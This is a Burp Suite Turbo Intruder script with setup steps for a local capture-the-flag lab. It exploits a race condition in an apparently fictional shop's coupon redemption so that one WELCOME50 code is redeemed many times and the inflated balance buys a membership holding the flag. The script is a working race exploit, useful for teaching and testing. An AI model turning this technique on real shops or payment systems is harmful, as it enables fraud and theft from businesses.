# Turbo Intruder race script for Perkwise (race-02-coupon-redemption).
#
# How to use:
#   1. Start the lab in vulnerable mode:  make up LAB=race-02
#      (reset first with `make reset LAB=race-02` if you have already tested).
#   2. Sign in to http://127.0.0.1:8081 as Jamie Park
#      (jamie.park@perkwise.test / shopper123) and proxy the browser through Burp.
#   3. Trigger one redemption from the wallet page, then find the request in
#      Burp HTTP history / Repeater:
#        POST /api/coupons/redeem
#        Content-Type: application/json
#        Cookie: session=...
#        {"code":"WELCOME50"}
#   4. Right-click the request -> Extensions -> Turbo Intruder ->
#      Send to Turbo Intruder.
#   5. Replace the editor contents with this script and click Attack.
#   6. Refresh the Perkwise wallet page. In vulnerable mode the background
#      worker confirms several WELCOME50 redemptions (up to its 8 concurrent
#      review slots), pushing the wallet past the $120 Founders' Circle price.
#      Open /membership, buy the membership with the inflated balance, and read
#      the flag.
#
# The app queues each redemption and returns HTTP 202 immediately; the real
# time-of-check/time-of-use race happens in the async promo-review worker.
# Releasing all requests together through a gate keeps the pending queue full
# while the worker's first 8 jobs are inside the 800 ms review delay.

REQUESTS = 24


def replace_request(req, path, body):
    """Return a copy of req with a new path and JSON body."""
    if isinstance(req, bytes):
        req = req.decode("utf-8", "replace")

    if "\r\n\r\n" in req:
        head = req.split("\r\n\r\n", 1)[0]
    else:
        head = req
    lines = head.split("\r\n")
    first = lines[0].split(" ")
    method = first[0] if len(first) > 0 else "POST"
    version = first[2] if len(first) > 2 else "HTTP/1.1"

    headers = []
    for header in lines[1:]:
        lower = header.lower()
        if lower.startswith("content-length:") or lower.startswith("transfer-encoding:"):
            continue
        headers.append(header)
    headers.append("Content-Length: " + str(len(body.encode("utf-8"))))

    return "\r\n".join([method + " " + path + " " + version] + headers) + "\r\n\r\n" + body


def queueRequests(target, wordlists):
    kwargs = {
        "endpoint": target.endpoint,
        "concurrentConnections": REQUESTS,
        "requestsPerConnection": 1,
        "pipeline": False,
    }
    # Engine.BURP2 enables single-packet / last-byte race timing on modern Burp.
    burp2 = getattr(Engine, "BURP2", None)
    if burp2 is not None:
        kwargs["engine"] = burp2
    engine = RequestEngine(**kwargs)

    redeem_body = '{"code":"WELCOME50"}'
    redeem_request = replace_request(
        target.req, "/api/coupons/redeem", redeem_body
    )

    # Release every request together so all rows commit before the worker's
    # first 8 concurrent reviews finish their simulated 800 ms promo check.
    gate = "welcome50-burst"
    for _ in range(REQUESTS):
        engine.queue(redeem_request, gate=gate)
    engine.openGate(gate)

    engine.complete(timeout=120)


def handleResponse(req, interesting):
    response = str(req.response or "")
    if req.status == 202 and '"ok":true' in response.replace(" ", ""):
        print("[*] WELCOME50 accepted into the promo queue (HTTP 202)")
    table.add(req)
